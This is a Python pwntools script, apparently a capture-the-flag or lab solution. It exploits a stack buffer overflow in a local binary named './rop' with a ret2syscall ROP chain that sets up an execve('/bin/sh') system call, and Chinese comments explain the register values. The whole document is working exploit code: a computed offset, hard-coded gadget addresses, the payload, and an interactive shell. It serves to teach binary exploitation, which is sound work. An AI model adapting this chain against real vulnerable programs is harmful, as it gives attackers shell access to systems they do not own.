#!/usr/bin/env python3
from pwn import *

EBP = 0xffffaa78 
BUF = 0xffffaa0c  
OFFSET = EBP - BUF + 4

POP_EAX_RET = 0x080bb196
POP_EDX_ECX_EBX_RET = 0x0806eb90
INT_80 = 0x08049421
BIN_SH = 0x080be408

# execve 执行 /bin/sh，将当前进程替换为 Shell 程序
# 需要寄存器满足以下参数：
# ➢ eax = 0xb (x86 一般用 eax 传递系统调用号)
# ➢ ebx = addr('/bin/sh')
# ➢ ecx = 0
# ➢ edx = 0

payload = (OFFSET * b'A' \
           + p32(POP_EAX_RET) + p32(0xb) \
           + p32(POP_EDX_ECX_EBX_RET) + p32(0) + p32(0) + p32(BIN_SH) \
           + p32(INT_80))
sh = process('./rop')
sh.sendline(payload)
sh.interactive()
